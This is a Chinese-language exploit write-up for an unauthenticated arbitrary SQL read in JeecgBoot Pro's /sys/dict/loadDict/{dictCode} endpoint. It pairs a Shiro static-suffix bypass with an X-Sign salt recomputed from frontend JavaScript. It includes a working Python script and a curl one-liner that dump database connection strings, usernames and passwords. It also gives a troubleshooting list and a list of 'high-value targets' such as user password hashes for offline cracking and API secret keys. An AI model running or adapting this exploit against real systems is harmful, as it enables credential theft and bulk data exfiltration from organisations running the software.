# JeecgBoot Pro /sys/dict/loadDict/{dictCode} 零凭据任意 SQL 读取

## 一句话
`/jeecgboot/sys/dict/loadDict/{dictCode}` 的 dictCode 第 4 段被原样拼进 WHERE，
配合 Shiro 静态后缀 anon（`.js`/`.pdf`）+ 前端硬编码 X-Sign 盐离线复算，
**不需要任何账号/Token/Cookie** 即可对目标库（以及数据源配置里登记的其它库）执行任意只读 SQL
并把结果集直接回显出来。

## 前置条件
1. JeecgBoot 3.x / Pro 3.9.x；API 前缀多为 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取；猜 `/jeecg-boot` 会落到 SPA 兜底）。
2. ShiroConfig 静态后缀 anon 生效：`.js/.css/.html/.png/.jpg/.pdf/...` 结尾不要求 token。
3. 前端匿名可读 `/js/signMd5Utils-<hash>.js`，内含盐与 `getSign()`。
4. 服务端开了 X-Sign 校验（缺签名回 `{"code":500,"success":false,"message":"Sign签名校验失败，请求参数不完整！"}`）。

## 根因（三层叠在一起才成立）
**① dictCode 语法**：`{表名},{text列},{value列},{条件}`
服务端拼成 `select {text列} as text, {value列} as value from {表名} where {条件}`。
- 前三段有弱黑名单（`count(*)`/`user()` 等会回「参数存在SQL注入风险」）；
- **第 4 段条件表达式原样拼进 WHERE，不做任何过滤**。

**② 后缀绕 Shiro**：Spring Boot 3 无后缀模式匹配，但 `loadDict/{dictCode}` 的最后一段就是路径变量，
值末尾带 `.js` 即可命中 anon 规则。为让 SQL 仍然合法，把后缀藏进 MySQL 用户变量名
（用户变量名允许含 `.`）：条件写 `1=1&&(@a.js:=1)&&@a.js`；`.pdf` 同理 `1=1&&(@x.pdf:=1)&&@x.pdf`。

**③ X-Sign 可离线复算**：盐硬编码在前端匿名资源里。
```
x-path-variable = 路径最后一段（整个 dictCode，逐字，含 && ( ) . : =）
sign = MD5( JSON.stringify( sortAsc( merge(parseQuery(url), pathParams, body) ) ) + 盐 ).toUpperCase()
头：X-Sign: <sign>    X-TIMESTAMP: <13 位毫秒>    X-Version: v3
```
GET 无 query/body 时，参与签名的只有 `{"x-path-variable":"<dictCode>"}`。
签名输入必须与**实际发出去的路径段逐字一致**（编码过、大小写变过都会 500）。

## 复现脚本
```python
#!/usr/bin/env python3
# JeecgBoot /sys/dict/loadDict/{dictCode} 任意 SQL 读取（零凭据）
import hashlib, json, re, sys, time
import requests

HOST   = sys.argv[1] if len(sys.argv) > 1 else "https://admin.example.com"
PREFIX = sys.argv[2] if len(sys.argv) > 2 else "/jeecgboot"

s = requests.Session(); s.trust_env = False; s.verify = False   # 关键：绕系统代理

def get_salt(host):
    # 文件名带前端构建 hash，从首页/index.html 里抓
    for page in ("/", "/index.html"):
        try:
            html = s.get(host + page, timeout=10).text
        except Exception:
            continue
        for name in re.findall(r"/js/signMd5Utils-[A-Za-z0-9_\-]+\.js", html):
            js = s.get(host + name, timeout=10).text
            m = re.findall(r"['\"]([0-9a-z]{28,40})['\"]", js)
            if m:
                print("[*] salt from", name)
                return m[0]
    raise SystemExit("salt not found: 手工打开首页抓 /js/signMd5Utils-*.js")

SALT = get_salt(HOST)

def sign(dc):
    payload = json.dumps({"x-path-variable": dc}, separators=(",", ":"), sort_keys=True)
    return hashlib.md5((payload + SALT).encode()).hexdigest().upper()

def load(dc):
    url = f"{HOST}{PREFIX}/sys/dict/loadDict/{dc}"
    h = {"X-Sign": sign(dc), "X-TIMESTAMP": str(int(time.time() * 1000)), "X-Version": "v3"}
    r = s.get(url, headers=h, timeout=20)
    return r.status_code, r.text

if __name__ == "__main__":
    # 0) 对照：不带签名，只证明 .js 后缀已越过 Shiro（应为 200 + Sign 校验失败）
    print(load("sys_dict,name,id.js")[1][:200])

    # 1) 主流程：读数据源配置（表名按实际实例调整；JeecgBoot 默认 sys_data_source）
    for col in ("db_url", "db_username", "db_password", "name"):
        dc = f"sys_data_source,{col},id,1=1&&(@a.pdf:=1)&&@a.pdf"
        code, body = load(dc)
        print(f"[{col}] {code} {body[:400]}")
```
（把 `sys_data_source` 换成目标上实际存在的表；也可用 `information_schema.tables` 先枚举。）

## 裸 curl 写法
```bash
H='https://<HOST>'; P='/jeecgboot'; SALT='<从 signMd5Utils-*.js 取的盐>'
DC='sys_data_source,db_url,id,1=1&&(@a.js:=1)&&@a.js'
SIGN=$(python3 -c 'import hashlib,json,sys;print(hashlib.md5((json.dumps({"x-path-variable":sys.argv[1]},separators=(",",":"))+sys.argv[2]).encode()).hexdigest().upper())' "$DC" "$SALT")
curl -sk --noproxy '*' "$H$P/sys/dict/loadDict/$DC" \
  -H "X-Sign: $SIGN" -H "X-TIMESTAMP: $(date +%s%3N)" -H 'X-Version: v3'
```

## 判据
- 命中：HTTP 200 + `{"code":0,"message":"","result":[{"text":"...","value":"..."},...]}` —— 结果集直接回显，即任意 SQL 读取成立。
- `code:500 "Sign签名校验失败，请求参数不完整！"` → 签名不对（盐错/路径段不一致/字段顺序/JSON 有空格）。
- `401 / 93B "token为空!"` → 路径末尾没带 anon 后缀，或前缀猜错。
- `"参数存在SQL注入风险"` → 脏词落在前三段（表名/列名），换列名或把条件全部塞到第 4 段。
- 500 + SQL 异常文案 → 表/列不存在，先枚举 `information_schema.tables` / `columns`。

## 失败时的常见原因
1. 本机挂着系统代理：代理页返回 200 HTML，误判成功 → 一律 `--noproxy '*'` / `trust_env=False`。
2. 路径段被 URL 编码（`%28`、`%26`）后签名按原文算，两边不一致 → 直接拼裸串、不要二次编码。
3. `&&` 没加引号被 shell 吃掉 → URL 整段加单引号。
4. 前端升级后 signMd5Utils 文件名带新 hash → 先抓首页重新取盐。
5. 表名照搬本文的 `sys_data_source` 而实例改过表名 → 用 information_schema 先看。

## 高价值读取目标（只读）
- `sys_data_source`：`db_url` / `db_username` / `db_password`（口令是密文，但连接串与账号已足够定位生产 RDS）。
- `sys_user`：`username` / `password` / `salt`（离线爆破材料）。
- `open_api_auth`：`ak` / `sk`。
- 任意业务表（订单、会员、余额等）；跨库可在表名前加库名（取决于该数据源账号权限）。

## 影响与边界
- 定级：High —— 非预期任意 SQL 读取 / 敏感配置与凭据泄露（读档）。
- 该原语是 **只读**（WHERE 条件位置），写库/改余额需要另找写入叶；历史上同目标 Druid `sql.json`/`weburi.json` 里留存大量同原语匿名请求，说明长期被利用。
- 取数纪律：只取样本（≤10 行），不导出用户全表、不写库。